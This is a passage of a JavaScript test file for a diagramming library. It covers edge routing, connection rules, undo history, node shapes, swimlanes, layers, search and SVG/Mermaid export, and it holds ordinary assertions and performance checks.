    const injector = createEnvironmentInjector([flow.NFlowStore]);
    injectors.push(injector);
    const store = injector.get(flow.NFlowStore);
    store.setNodes(nodes);
    store.setEdges(edges);
    return store;
  };
  const box = (id, x, y, rest = {}) => ({ id, position: at(x, y), width: 100, height: 60, data: { label: id }, ...rest });
  const link = (source, target, rest = {}) => ({ id: source + target, source, target, ...rest });
  const isOrthogonal = (points) =>
    points.every((p, i) => i === 0 || Math.abs(p.x - points[i - 1].x) < 0.51 || Math.abs(p.y - points[i - 1].y) < 0.51);
  const goesThrough = (points, { x, y }) =>
    points.some((b, i) => {
      const a = points[i - 1];
      return (
        a && x >= Math.min(a.x, b.x) - 0.6 && x <= Math.max(a.x, b.x) + 0.6 &&
        y >= Math.min(a.y, b.y) - 0.6 && y <= Math.max(a.y, b.y) + 0.6
      );
    });

  // Every marker has a drawing that fits in its view box.
  const markerTypes = [
    'arrow', 'arrowclosed', 'triangle', 'diamond', 'diamondopen', 'circle', 'circleopen', 'square', 'bar', 'crowfoot',
  ];
  assert.equal(new Set(markerTypes.map((type) => JSON.stringify(core.getMarkerShape(type)))).size, 10);
  assert.deepEqual(core.getDashArray('solid', 2), []);
  assert.deepEqual(core.getDashArray('dashed', 2), [8, 6]);
  assert.deepEqual(core.getDashArray([4, 1], 2), [4, 1]);
  assert.deepEqual(core.getDashArray([0, 0], 2), []);
  assert.deepEqual(core.getDashArray([-1, 3], 2), []);

  // Places on a line
  const line = 'M0,0 L100,0 L100,100';
  assert.deepEqual(core.getPointOnPath(line, 0.25), at(50, 0));
  assert.deepEqual(core.getPointOnPath(line, 2), at(100, 100));
  assert.equal(core.getClosestPathPosition(line, at(130, 50)), 0.75);
  const bow = core.getBezierPath({ sourceX: 0, sourceY: 0, targetX: 200, targetY: 100 });
  const half = core.getPointOnPath(bow.path, 0.5);
  assert.ok(Math.hypot(half.x - 100, half.y - 50) < 1);

  // An orthogonal route goes through its waypoints, and never goes diagonal nor back over itself.
  const sides = ['left', 'right', 'top', 'bottom'];
  for (const sourcePosition of sides) {
    for (const targetPosition of sides) {
      for (const points of [
        [at(150, 37)], [at(-80, 200)], [at(150, 0)], [at(60, -90), at(260, 140)], [at(150, 50), at(150, 90)],
      ]) {
        const route = core.getOrthogonalRoute(at(0, 0), at(300, 100), points, { sourcePosition, targetPosition });
        const name = `${sourcePosition} to ${targetPosition} by ${JSON.stringify(points)}: ${JSON.stringify(route)}`;
        assert.ok(isOrthogonal(route), name);
        assert.ok(points.every((p) => goesThrough(route, p)), name);
        assert.deepEqual([route[0], route.at(-1)], [at(0, 0), at(300, 100)], name);
        const out = { left: [-1, 0], right: [1, 0], top: [0, -1], bottom: [0, 1] };
        const leaves = [route[1].x - route[0].x, route[1].y - route[0].y].map(Math.sign);
        const arrives = [route.at(-2).x - 300, route.at(-2).y - 100].map(Math.sign);
        assert.deepEqual(leaves.map((n) => n + 0), out[sourcePosition], name);
        assert.deepEqual(arrives.map((n) => n + 0), out[targetPosition], name);
      }
    }
  }

  // Moving a part of the line keeps the other ones, and the route still follows the nodes.
  const z = core.getSmoothStepPath({ sourceX: 0, sourceY: 0, targetX: 200, targetY: 100 }).points;
  assert.deepEqual(z, [at(0, 0), at(100, 0), at(100, 100), at(200, 100)]);
  assert.deepEqual(core.moveRouteSegment(z, 1, 40), [at(140, 50)]);
  const wayOf = (source, points) => core.getOrthogonalRoute(source, at(200, 100), points);
  assert.deepEqual(wayOf(at(0, 0), [at(140, 50)]), [at(0, 0), at(140, 0), at(140, 100), at(200, 100)]);
  assert.deepEqual(wayOf(at(0, 20), [at(140, 50)]), [at(0, 20), at(140, 20), at(140, 100), at(200, 100)]);
  const flat = core.getSmoothStepPath({ sourceX: 0, sourceY: 0, targetX: 300, targetY: 0 }).points;
  const raised = core.getOrthogonalRoute(at(0, 0), at(300, 0), core.moveRouteSegment(flat, 0, -50));
  assert.deepEqual(raised, [at(0, 0), at(75, 0), at(75, -50), at(225, -50), at(225, 0), at(300, 0)]);

  // The branches of a tree share their trunk, also when the targets are not in a row.
  const tree = [at(0, 100), at(-200, 100), at(200, 180)].map((target) => ({
    key: 'boss', source: at(0, 0), sourcePosition: 'bottom', target,
  }));
  const trunk = core.getTrunkLengths(tree).get('boss');
  assert.equal(trunk, 50);
  const branch = ({ target }) =>
    core.getTreePath({
      sourceX: 0, sourceY: 0, sourcePosition: 'bottom', targetX: target.x, targetY: target.y, targetPosition: 'top', trunk,
    }).points;
  assert.deepEqual(branch(tree[2]), [at(0, 0), at(0, 50), at(200, 50), at(200, 180)]);
  assert.deepEqual(branch(tree[0]), [at(0, 0), at(0, 100)]);

  // The store: look, texts and moves
  let store = makeStore(
    [box('a', 0, 0), box('b', 300, 200)],
    [link('a', 'b', {
      type: 'smoothstep', label: 'yes', startLabel: '1', endLabel: 'n', selected: true,
      markerStart: 'bar', markerEnd: 'crowfoot', strokeDash: 'dotted', lineCap: 'butt',
    })],
  );
  const edge = () => store.edges()[0];
  const line0 = () => store.resolvedEdges()[0];
  assert.deepEqual([line0().dashes, line0().lineCap], [[0.1, 5], 'butt']);
  assert.deepEqual(store.resolvedMarkers().map((m) => m.type), ['bar', 'crowfoot']);
  assert.ok(line0().startLabelPlace.x > 100 && line0().endLabelPlace.x < 300);
  assert.deepEqual(store.edgeParts().get('ab').map((p) => p.kind), ['startLabel', 'segment', 'segment', 'label', 'segment', 'endLabel']);
  const middle = line0().points[1].x;
  store.recordHistorySnapshot();
  store.moveEdgeSegment('ab', 1, 30);
  assert.equal(line0().points[1].x, middle + 30);
  assert.ok(isOrthogonal(line0().points));
  store.undo();
  assert.equal(edge().waypoints, undefined);
  store.configure({ snapToGrid: true, snapGrid: [50, 50] });
  store.moveEdgeSegment('ab', 1, 30);
  assert.equal(line0().points[1].x % 50, 0);
  store.configure({ snapToGrid: false });
  store.clearEdgeWaypoints('ab');
  store.moveEdgeLabel('ab', 0);
  assert.deepEqual([line0().labelX, line0().labelY], [line0().sourceX, line0().sourceY]);
  store.setEdgeLabel('ab', '  no ');
  assert.equal(edge().label, 'no');
  store.setEdgeLabel('ab', '', 'endLabel');
  assert.equal(edge().endLabel, undefined);
  store.undo();
  assert.equal(edge().endLabel, 'n');
  const picture = store.exportSvg();
  assert.match(picture, /stroke-dasharray="0.1 5"/);
  assert.match(picture, /marker-start=.*marker-end=/);
  assert.match(picture, />n<\/text>/);

  // With the keyboard, each part moves and a held key is one step to undo.
  store = makeStore([box('a', 0, 0), box('b', 300, 200)], [link('a', 'b', { type: 'step', selected: true })]);
  store.focusNextEdgePart();
  assert.equal(store.focusNextEdgePart().kind, 'segment');
  const before = line0().points[1].x;
  store.moveActiveEdgePart(0, 16);
  assert.equal(edge().waypoints, undefined, 'A vertical line does not move up or down');
  store.moveActiveEdgePart(16, 0);
  store.moveActiveEdgePart(16, 0);
  store.moveActiveEdgePart(16, 0);
  assert.equal(line0().points[1].x, before + 48);
  assert.equal(store.activeEdgePart().kind, 'point');
  store.undo();
  assert.equal(edge().waypoints, undefined);
  assert.equal(store.canUndo(), false);
  store.redo();
  store.activateEdgePart('ab', store.edgeParts().get('ab').find((p) => p.kind === 'point'));
  assert.equal(store.removeActiveEdgePart(), true);
  assert.equal(edge().waypoints, undefined);
  while (store.focusNextEdgePart());
  assert.equal(store.activeEdgePart(), null);

  // A new point goes between the ones next to it.
  store = makeStore([box('a', 0, 0), box('b', 600, 0)], [link('a', 'b', { type: 'straight', waypoints: [at(200, 30), at(400, 30)] })]);
  store.addEdgeWaypoint('ab', at(300, 30));
  assert.deepEqual(edge().waypoints.map((p) => p.x), [200, 300, 400]);

  // Rules
  const handle = (nodeId, type, rest = {}) => ({
    id: null, nodeId, type, position: type === 'source' ? 'right' : 'left',
    x: type === 'source' ? 95 : -5, y: 25, width: 10, height: 10, isConnectable: true, ...rest,
  });
  const rules = (edges = [link('a', 'b'), link('b', 'c')]) => {
    const s = makeStore([box('a', 0, 0), box('b', 300, 0), box('c', 600, 0)], edges);
    for (const id of ['a', 'b', 'c']) {
      s.registerHandle(handle(id, 'source', id === 'a' ? { maxConnections: 1 } : {}));
      s.registerHandle(handle(id, 'target', id === 'c' ? { maxConnections: 1 } : {}));
    }
    return s;
  };
  const connect = (s, from, to, type = 'source') => {
    s.startConnection(from, null, type, 'right');
    s.updateConnection(at({ a: 0, b: 300, c: 600 }[to] + (type === 'source' ? 0 : 100), 30));
    return s.completeConnection();
  };
  store = rules();
  const con = (source, target) => ({ source, target, sourceHandle: null, targetHandle: null });
  assert.equal(store.getConnectionIssue(con('a', 'c')), 'limit');
  assert.equal(store.getConnectionIssue(con('b', 'c'), 'bc'), null, 'The edge that changes does not count');
  assert.equal(store.getConnectionIssue(con('c', 'a')), null);
  store.configure({ allowCycles: false });
  assert.equal(store.getConnectionIssue(con('c', 'a')), 'cycle');
  assert.equal(connect(store, 'c', 'a'), null);
  assert.match(store.ariaAnnouncement(), /cycle/);
  assert.equal(connect(store, 'a', 'c', 'target'), null, 'A cycle also counts from the target');
  store.startConnection('a', null, 'source', 'right');
  assert.equal(store.connectionState(), null, 'A full handle does not start a connection');
  assert.equal(store.edges().length, 2);
  assert.equal(core.createsCycle(con('a', 'a'), []), true);
  // Healing the flow does not fill a handle twice.
  store = rules([link('a', 'b'), link('b', 'c'), { ...link('b', 'x'), target: 'd' }]);
  store.setNodes([...store.nodes(), box('d', 600, 200)]);
  assert.equal(store.deleteNodesAndReconnect(['b']).length, 1);

  // Approval
  store = rules([]);
  const connected = [];
  store.bindHostCallbacks({ onConnectCommit: (c) => connected.push(c.source + c.target) });
  store.configure({ approveConnection: () => false });
  assert.equal(connect(store, 'a', 'b'), null);
  assert.equal(store.edges().length, 0);
  store.configure({ approveConnection: () => true });
  assert.equal(connect(store, 'a', 'b').target, 'b');
  let answer;
  store.configure({ approveConnection: () => new Promise((yes, no) => (answer = { yes, no })) });
  const settle = () => new Promise((done) => setTimeout(done));
  assert.equal(connect(store, 'b', 'c'), null);
  assert.equal(store.pendingConnections().length, 1);
  assert.equal(store.resolvedPendingLines().length, 1);
  assert.equal(store.isHandleFull('c', 'target', null), true, 'What waits for an answer also counts');
  answer.yes(true);
  await settle();
  assert.deepEqual(connected, ['ab', 'bc']);
  assert.equal(store.pendingConnections().length, 0);
  // A node that goes away in the meantime
  assert.equal(connect(store, 'c', 'b'), null);
  store.deleteNode('c');
  answer.yes(true);
  await settle();
  assert.deepEqual([store.edges().length, store.pendingConnections().length], [1, 0]);
  // An error is a no
  store.configure({ approveConnection: () => Promise.reject(new Error('offline')) });
  const { error } = console;
  const logged = [];
  console.error = (...args) => logged.push(args);
  assert.equal(connect(store, 'b', 'a'), null);
  await settle();
  console.error = error;
  assert.equal(logged.length, 1);
  assert.equal(store.edges().length, 1);
  store.configure({ approveConnection: undefined });

  // A change only costs the edges that it affects.
  for (const [count, type] of [[5000, 'bezier'], [500, 'smart']]) {
    const graph = core.generateStressGraph(count);
    store = makeStore(graph.nodes, graph.edges.map((e) => ({ ...e, type })));
    store.resolvedEdges();
    const moving = graph.nodes.find((n) => n.id === graph.edges[count / 2].source);
    store.configure({ enableHelperLines: false });
    const start = new Map([[moving.id, moving.position]]);
    const times = [];
    for (let i = 1; i <= 15; i++) {
      const old = new Set(store.resolvedEdges());
      const from = performance.now();
      store.moveNodesByStartPositions(start, i * 7, i * 5, moving.id);
      const lines = store.resolvedEdges();
      times.push(performance.now() - from);
      const changed = lines.filter((item) => !old.has(item));
      assert.ok(changed.length > 0 && changed.length < 40, `${changed.length} edges changed`);
      const own = (item) => item.edge.source === moving.id || item.edge.target === moving.id;
      assert.ok(type === 'smart' || changed.every(own));
    }
    const median = times.sort((a, b) => a - b)[7];
    // About 15 and 2 ms on a desktop. The limits of time are wide, because CI is slower.
    assert.ok(median < 400, `${type}: ${median.toFixed(1)} ms for each step`);
    if (type === 'smart') {
      // What it remembers is what it would calculate from nothing, which takes ten times more.
      const fresh = makeStore(store.nodes(), store.edges());
      const from = performance.now();
      const paths = fresh.resolvedEdges().map((e) => e.path);
      const whole = performance.now() - from;
      assert.deepEqual(store.resolvedEdges().map((e) => e.path), paths);
      assert.ok(median < whole / 2, `A step takes ${median.toFixed(1)} ms, and the whole graph ${whole.toFixed(1)}`);
    }
  }

  for (const injector of injectors) injector.destroy();
}

// 16. Shapes, symbols of the application, and nodes from a palette
{
  const size = { width: 200, height: 100 };
  const shape = (appearance, rest = {}) => ({ id: 's', type: 'shape', position: { x: 0, y: 0 }, ...size, data: { title: 'S' }, appearance, ...rest });
  const bounds = (path) => {
    const points = core.getOutlinePoints(path).flat();
    const [xs, ys] = [points.map((p) => p.x), points.map((p) => p.y)];
    return [Math.min(...xs), Math.min(...ys), Math.max(...xs), Math.max(...ys)].map((n) => Math.round(n * 10) / 10);
  };

  // All of them stay inside the node, and their handles are on the outline.
  assert.equal(core.N_FLOW_SHAPES.length, 16);
  for (const { name } of core.N_FLOW_SHAPES) {
    for (const [width, height] of [[200, 100], [40, 32], [60, 300]]) {
      const look = core.getShapeGeometry(shape({ shape: name }, { width, height }));
      const [x1, y1, x2, y2] = bounds(look.path);
      assert.ok(x1 >= -0.5 && y1 >= -0.5 && x2 <= width + 0.5 && y2 <= height + 0.5, `${name} leaves ${width}x${height}`);
      assert.ok(!/NaN|Infinity/.test(look.path + look.details), name);
      assert.ok(look.anchors.every((a) => a.x >= x1 - 0.1 && a.x <= x2 + 0.1), name);
      assert.ok(look.anchors[0].x < look.anchors[1].x, name);
    }
  }

  // Any path of SVG: relative, short curves, arcs with the flags together.
  assert.equal(core.transformPath('m10 10h20v10H10z', 2, 1), 'M20 10L60 10L60 20L20 20Z');
  assert.deepEqual(bounds(core.transformPath('M0 50A50 50 0 01100 50A50 50 0 110 50Z', 1, 1)), [0, 0, 100, 100]);
  assert.deepEqual(bounds(core.transformPath('M0 0Q50 100 100 0T200 0', 1, 1)), [0, -50, 200, 50]);
  assert.deepEqual(bounds(core.transformPath('M0 0C0 40 40 40 40 0S80 -40 80 0', 1, 1)), [0, -30, 80, 30]);
  assert.equal(core.transformPath('nothing', 1, 1), '');

  const symbols = [
    { name: 'valve', path: 'M0 0L50 50L100 0V100L50 50L0 100Z', ports: [{ id: 'top', type: 'source', position: 'top' }, { id: 'in', type: 'target' }] },
    { name: 'dot', path: 'M0 0H100V100H0Z', keepAspectRatio: true },
    { name: 'note', path: ({ width, height }) => `M0 0H${width}V${height}Z`, details: 'M0 0L100 100' },
  ];
  const valve = core.getShapeGeometry(shape({ shape: 'valve' }), size, symbols);
  assert.deepEqual(bounds(valve.path), [0, 0, 200, 100]);
  assert.deepEqual(valve.anchors.map(({ id, x, y, position }) => [id, x, y, position]), [['in', 0, 50, 'left'], ['top', 100, 50, 'top']]);
  assert.deepEqual(bounds(core.getShapeGeometry(shape({ shape: 'dot' }), size, symbols).path), [50, 0, 150, 100]);
  assert.deepEqual(core.getShapeGeometry(shape({ shape: 'note' }), size, symbols).path, 'M0 0H200V100Z');
  assert.equal(core.getShapeGeometry(shape({ shape: 'note' }), size, symbols).details, 'M0 0L200 100');
  assert.equal(core.getShapeGeometry(shape({ shape: 'missing' })).shape, 'rectangle');

  // Colors and lines
  assert.equal(core.getShapeGeometry(shape({ fill: '#ffff00' })).textColor, '#000000');
  assert.equal(core.getShapeGeometry(shape({ fill: '#102040' })).textColor, '#ffffff');
  assert.equal(core.getShapeGeometry(shape({ fill: 'red' })).fill, null);
  const svg = core.exportFlowToSvg([shape({ shape: 'valve', fill: '#ffff00', strokeWidth: 3, strokeDash: 'dashed' })], [], { shapes: symbols });
  assert.match(svg, /M0 0L100 50L200 0/);
  assert.match(svg, /fill="#ffff00" stroke="#659bff" stroke-width="3" stroke-dasharray="12 9"/);
  assert.equal(core.resolveMarker('none', '#000'), null);

  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);
  store.setContainerBounds({ x: 0, y: 0 }, { width: 800, height: 600 });
  store.configure({ shapes: symbols });
  store.setNodes([shape({ shape: 'valve' }), { ...shape({}), id: 't-1', position: { x: 400, y: 200 } }]);
  store.setEdges([{ id: 'e', source: 's', target: 't-1', type: 'straight' }]);
  // The line leaves from the side of the handle.
  assert.match(store.resolvedEdges()[0].path, /^M100,50 L/);
  assert.equal(store.resolvedEdges()[0].sourcePosition ?? 'top', 'top');

  const item = { id: 't', type: 'shape', label: 'Tank', appearance: { shape: 'dot' }, shapePorts: [{ id: 'x', type: 'source' }], defaultData: { title: 'Tank' } };
  const first = store.insertItem(item);
  assert.equal(first.id, 't-2', 'It does not take a name that is in use');
  assert.deepEqual([first.appearance, first.selected], [{ shape: 'dot' }, true]);
  assert.notEqual(first.appearance, item.appearance);
  const second = store.insertItem(item);
  assert.deepEqual([second.position.x - first.position.x, second.position.y - first.position.y], [24, 24]);
  const big = store.insertItem(item, { position: { x: 100, y: 100 }, size: { width: 60, height: 40 } });
  assert.deepEqual([big.position, big.width, big.height], [{ x: 70, y: 80 }, 60, 40]);
  assert.equal(store.insertItem({ id: 'plain', label: 'Plain' }).width, undefined);
  store.undo();
  store.undo();
  assert.equal(store.nodes().length, 4);

  // Changes of the same property, one after another, are one step.
  for (const width of [50, 60, 70]) store.updateNodes(['s', 't-1'], () => ({ width }), 'width');
  store.updateNodes(['s'], (n) => ({ appearance: { ...n.appearance, fill: '#000000' } }), 'fill');
  assert.deepEqual(store.nodes().slice(0, 2).map((n) => n.width), [70, 70]);
  store.undo();
  assert.equal(store.nodes()[0].appearance.fill, undefined);
  store.undo();
  assert.deepEqual(store.nodes().slice(0, 2).map((n) => n.width), [200, 200]);
  store.updateEdges(['e'], () => ({ markerEnd: 'none' }), 'markerEnd');
  assert.equal(store.edges()[0].markerEnd, 'none');
  store.undo();

  store.startDrawing(item);
  assert.equal(store.drawing(), item);
  assert.deepEqual([store.stopDrawing(), store.stopDrawing(), store.drawing()], [true, false, null]);
  store.configure({ interactive: false });
  store.startDrawing(item);
  assert.deepEqual([store.drawing(), store.insertItem(item)], [null, null]);
  injector.destroy();

  // Thousands of nodes can appear at once.
  const many = createEnvironmentInjector([flow.NFlowStore]);
  const big5k = many.get(flow.NFlowStore);
  const from = performance.now();
  for (let i = 0; i < 5000; i++) {
    big5k.updateNodeDimensions('n' + i, { width: 100, height: 50 });
    big5k.registerHandle({ nodeId: 'n' + i, type: 'source', id: null, position: 'right', x: 0, y: 0, width: 8, height: 8 });
  }
  assert.equal(big5k.handles().size, 5000);
  assert.ok(performance.now() - from < 2000, 'The cost of each node grows with the graph');
  many.destroy();
}

// v0.13.0: lanes, layers, search and outline
{
  const lanes = (extra = {}) => ({
    id: 'pool',
    type: 'lanes',
    position: { x: 100, y: 50 },
    data: { title: 'Order' },
    lanes: {
      lanes: [
        { id: 'a', label: 'Sales', size: 100 },
        { id: 'b', label: 'Almacén', size: 120 },
      ],
      phases: [
        { id: 'p', label: 'Start', size: 200 },
        { id: 'q', label: 'End', size: 200 },
      ],
      ...extra,
    },
  });
  const child = (id, x, y, extra = {}) => ({ id, parentId: 'pool', position: { x, y }, width: 60, height: 40, data: { title: id }, ...extra });
  const at = (nodes, id) => nodes.find((n) => n.id === id);

  const layout = core.getLanesLayout(lanes());
  assert.deepEqual([layout.width, layout.height], [436, 286]);
  assert.deepEqual(layout.content, { x: 36, y: 66, width: 400, height: 220 });
  assert.deepEqual(core.getNodeDimensions(lanes(), new Map([['pool', { width: 1, height: 1 }]])), { width: 436, height: 286 });
  const columns = core.getLanesLayout(lanes({ direction: 'vertical' }));
  assert.deepEqual([columns.width, columns.height], [30 + 220, 72 + 400]);
  // Without phases, the length is the one of the node.
  assert.equal(core.getLanesLayout({ ...lanes({ phases: [] }), width: 500 }).width, 500);
  assert.equal(core.getLanesLayout({ id: 'x', position: { x: 0, y: 0 }, data: {} }), null);

  // n1 in lane a and phase p, n2 in lane b and phase q
  const graph = [lanes(), child('n1', 50, 80), child('n2', 260, 180)];
  const place = (nodes, id) => {
    const { lane, phase } = core.getNodeLane(at(nodes, id), at(nodes, 'pool'));
    return [lane?.id, phase?.id];
  };
  assert.deepEqual([place(graph, 'n1'), place(graph, 'n2')], [['a', 'p'], ['b', 'q']]);

  const wider = core.changeLanes(graph, 'pool', { type: 'resize', band: 'lane', id: 'a', size: 150 });
  assert.deepEqual([at(wider, 'n1').position, at(wider, 'n2').position], [{ x: 50, y: 80 }, { x: 260, y: 230 }]);
  // A lane does not get smaller than its nodes.
  const narrow = core.changeLanes(graph, 'pool', { type: 'resize', band: 'lane', id: 'a', size: 1 });
  assert.equal(at(narrow, 'pool').lanes.lanes[0].size, 80 + 40 - 66 + 12);

  const moved = core.changeLanes(graph, 'pool', { type: 'move', band: 'lane', id: 'a', by: 1 });
  assert.deepEqual([place(moved, 'n1'), place(moved, 'n2')], [['a', 'p'], ['b', 'q']]);
  assert.deepEqual([at(moved, 'n1').position.y, at(moved, 'n2').position.y], [200, 80]);
  assert.equal(core.changeLanes(graph, 'pool', { type: 'move', band: 'lane', id: 'a', by: -1 }), graph);

  // The lane next to one with nodes takes its place. An empty one leaves nothing.
  const removed = core.changeLanes(graph, 'pool', { type: 'remove', band: 'lane', id: 'b' });
  assert.deepEqual([at(removed, 'pool').lanes.lanes.map((l) => l.size), at(removed, 'n2').position], [[220], { x: 260, y: 180 }]);
  assert.equal(core.changeLanes(removed, 'pool', { type: 'remove', band: 'lane', id: 'a' }), removed);
  const added = core.changeLanes(graph, 'pool', { type: 'add', band: 'lane', item: { id: 'c', label: 'C', size: 90 }, after: 'a' });
  assert.equal(at(added, 'n2').position.y, 270);
  const without = core.changeLanes(added, 'pool', { type: 'remove', band: 'lane', id: 'c' });
  assert.equal(at(without, 'n2').position.y, 180);
  // The first phase needs a strip for its name, and the nodes go down with the lanes.
  const bare = [{ ...lanes({ phases: [] }), width: 436 }, child('n1', 50, 50)];
  const phased = core.changeLanes(bare, 'pool', { type: 'add', band: 'phase', item: { id: 'p', label: 'P', size: 10 } });
  assert.deepEqual([at(phased, 'pool').lanes.phases[0].size, at(phased, 'n1').position.y], [400, 80]);
  const back = core.changeLanes(phased, 'pool', { type: 'remove', band: 'phase', id: 'p' });
  assert.deepEqual([core.getLanesLayout(at(back, 'pool')).width, at(back, 'n1').position.y], [436, 50]);

  // In and out of the lanes
  const loose = [...graph, { ...child('n3', 200, 150), parentId: undefined }, { ...child('far', 900, 900), parentId: undefined }];
  const settled = core.settleInLanes(loose, ['n3', 'far']);
  assert.deepEqual([at(settled, 'n3').parentId, at(settled, 'n3').position], ['pool', { x: 100, y: 100 }]);
  assert.equal(at(settled, 'far'), at(loose, 'far'));
  const out = core.settleInLanes(graph.map((n) => (n.id === 'n1' ? { ...n, position: { x: -300, y: 0 } } : n)), ['n1']);
  assert.deepEqual([at(out, 'n1').parentId, at(out, 'n1').position], [undefined, { x: -200, y: 50 }]);
  const bound = graph.map((n) => (n.id === 'n1' ? { ...n, position: { x: -300, y: 0 }, extent: 'parent' } : n));
  assert.equal(core.settleInLanes(bound, ['n1']), bound);

  // Layers
  const layers = [{ id: 'back', label: 'Back' }, { id: 'front', label: 'Front', visible: false }];
  const layered = [
    { id: 'g', type: 'group', layer: 'front', position: { x: 0, y: 0 }, data: {} },
    { id: 'in', parentId: 'g', position: { x: 0, y: 0 }, data: {} },
    { id: 'own', parentId: 'g', layer: 'back', position: { x: 0, y: 0 }, data: {} },
    { id: 'free', layer: 'gone', position: { x: 0, y: 0 }, data: {} },
  ];
  const nodeLayers = core.resolveNodeLayers(layered, layers);
  assert.deepEqual([...nodeLayers].map(([id, l]) => [id, l.id]), [['g', 'front'], ['in', 'front'], ['own', 'back']]);
  assert.equal(core.getEdgeLayer({ id: 'e', source: 'g', target: 'in' }, nodeLayers, layers).id, 'front');
  assert.equal(core.getEdgeLayer({ id: 'e', source: 'g', target: 'own' }, nodeLayers, layers), null);
  assert.equal(core.getEdgeLayer({ id: 'e', source: 'g', target: 'own', layer: 'back' }, nodeLayers, layers).id, 'back');
  assert.deepEqual([...core.getEffectiveHiddenNodeIds(layered, { layers })].sort(), ['g', 'in', 'own']);
  const shut = [{ id: 'g', type: 'group', collapsed: true, position: { x: 0, y: 0 }, data: {} }, { id: 'in', parentId: 'g', position: { x: 0, y: 0 }, data: {} }];
  assert.equal(core.getEffectiveHiddenNodeIds(shut).size, 1);
  assert.equal(core.getEffectiveHiddenNodeIds(shut, { ignoreCollapsed: true }).size, 0);

  // Search
  const links = [{ id: 'e', source: 'n1', target: 'n2', label: 'Envío rápido' }];
  const found = (query, options) => core.searchFlow(graph, links, query, options).map((m) => m.id);
  assert.deepEqual(found('ALMACEN'), ['pool']);
  assert.deepEqual(found('rapido envio'), ['e']);
  assert.deepEqual(found('n'), ['pool', 'n1', 'n2', 'e']);
  assert.deepEqual([found('  '), found('zzz')], [[], []]);
  assert.deepEqual(found('envio', { hiddenNodeIds: new Set(['n2']) }), []);
  assert.deepEqual(found('secret', { getNodeText: (n) => (n.id === 'n2' ? 'secret' : '') }), ['n2']);

  // Outline
  const tree = core.getFlowOutline(graph, links);
  const names = (items) => items.map((i) => [i.key, names(i.children)]);
  assert.deepEqual(names(tree), [
    ['node:pool', [
      ['lane:pool:a', [['node:n1', [['out:e', []]]]]],
      ['lane:pool:b', [['node:n2', [['in:e', []]]]]],
    ]],
  ]);
  // A cycle of parents does not stop it.
  core.getFlowOutline([{ ...child('x', 0, 0), parentId: 'y' }, { ...child('y', 0, 0), parentId: 'x' }], []);

  // Exports
  const mermaid = core.exportFlowToMermaid(graph, links);
  assert.match(mermaid, /subgraph pool\["Order"\]\s+subgraph pool_a\["Sales"\]\s+n1\["n1"\]\s+end/);
  const svg = core.exportFlowToSvg(graph, links);
  assert.match(svg, /data-lanes-id="pool"/);
  assert.match(svg, />Almacén</);
  assert.doesNotMatch(core.exportFlowToSvg(layered, [{ id: 'e', source: 'g', target: 'in' }], { layers }), /data-node-id="in"/);

  // Store
  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);
  store.syncExternalNodes([...loose]);
  store.syncExternalEdges(links);
  store.syncExternalLayers([{ id: 'one', label: 'One' }, { id: 'two', label: 'Two' }]);
  const node = (id) => store.nodesById().get(id);

  store.selectNode('n3');
  assert.ok(store.changeLanes('pool', { type: 'resize', band: 'lane', id: 'a', size: 140 }));
  assert.equal(node('n2').position.y, 220);
  store.undo();
  assert.equal(node('n2').position.y, 180);
  store.settleNodes(['n3']);
  assert.equal(node('n3').parentId, 'pool');

  // Nodes of the same lanes can go in a group that stays in them.
  store.selectNode('n1');
  store.selectNode('n3', true);
  const group = store.groupSelectedNodes();
  assert.deepEqual([node(group.id).parentId, node('n1').parentId], ['pool', group.id]);
  const absolute = store.absolutePositions().get('n1');
  assert.deepEqual(absolute, { x: 150, y: 130 });
  store.undo();
  assert.deepEqual(store.absolutePositions().get('n1'), absolute);

  // Taking the lanes away leaves the nodes where they are.
  store.selectNode('pool');
  store.ungroupNode('pool');
  assert.deepEqual([node('pool'), node('n1').parentId ?? null, node('n1').position], [undefined, null, { x: 150, y: 130 }]);
  store.undo();

  store.selectNode('far');
  assert.ok(store.moveSelectedToLayer('two'));
  assert.ok(!store.canMoveToLayer('two'));
  assert.ok(store.commands().some((c) => c.id === 'layer-two' && c.submenu === 'Layer'));
  store.updateLayer('two', { locked: true });
  assert.equal(store.selectedNodes().length, 0);
  store.selectAll();
  assert.ok(!node('far').selected);
  store.selectNode('far');
  assert.ok(!node('far').selected);
  store.updateLayer('two', { locked: false, visible: false });
  assert.ok(store.effectiveHiddenNodeIds().has('far'));
  assert.equal(store.search('far').length, 0);
  // To show or to hide is not a step to undo, and undo does not change it.
  store.undo();
  assert.equal(node('far').layer, undefined);
  assert.equal(store.layers()[1].visible, false);
  store.redo();

  store.moveLayer('one', 1);
  assert.deepEqual(store.layers().map((l) => l.id), ['two', 'one']);
  store.removeLayer('two');
  assert.deepEqual([store.layers().length, node('far').layer], [1, undefined]);
  store.undo();
  assert.deepEqual([store.layers().map((l) => l.id), node('far').layer], [['two', 'one'], 'two']);
  assert.equal(store.addLayer().id, 'layer-3');
  const snapshot = store.toObject();
  assert.equal(snapshot.layers.length, 3);
  const extra = store.insertItem({ id: 'box', label: 'Box' });
  assert.equal(extra.layer, 'layer-3');

  // The search goes around and opens the groups.
  store.search('n');
  assert.equal(store.goToMatch(-1).id, 'e');
  assert.ok(store.edges()[0].selected);
  assert.equal(store.goToMatch(1).id, store.searchMatches()[0].id);
  store.closeSearch();
  assert.equal(store.searchMatches().length, 0);
  assert.ok(!store.canRunCommand('search'));

  // A palette can give lanes, with another size.
  const pool = store.insertItem(
    { id: 'pool', type: 'lanes', label: 'Pool', lanes: lanes().lanes },
    { position: { x: 3000, y: 3000 }, size: { width: 836, height: 506 } },
  );
  assert.deepEqual(store.getItemSize({ id: 'x', label: 'X', type: 'lanes', lanes: lanes().lanes }), { width: 436, height: 286 });
  assert.deepEqual([core.getLanesLayout(pool).width, core.getLanesLayout(pool).height], [836, 506]);
  injector.destroy();

  // The same for thousands of nodes
  const crowd = Array.from({ length: 5000 }, (_, i) => ({ id: 'n' + i, position: { x: (i % 70) * 200, y: Math.floor(i / 70) * 100 }, data: { title: 'Node ' + i } }));
  const wires = crowd.slice(1).map((n, i) => ({ id: 'e' + i, source: 'n' + i, target: n.id }));
  const from = performance.now();
  core.searchFlow(crowd, wires, 'node 49');
  core.getFlowOutline(crowd, wires);
  assert.ok(performance.now() - from < 2000, 'Search or outline are slow with 5000 nodes');
}

// v0.14.0: layouts
{
  const layouts = await import(pathToFileURL(layoutsBundlePath).href);
  const { signal } = new AbortController();
  let seed = 7;
  const random = () => (seed = (seed * 16807) % 2147483647) / 2147483647;
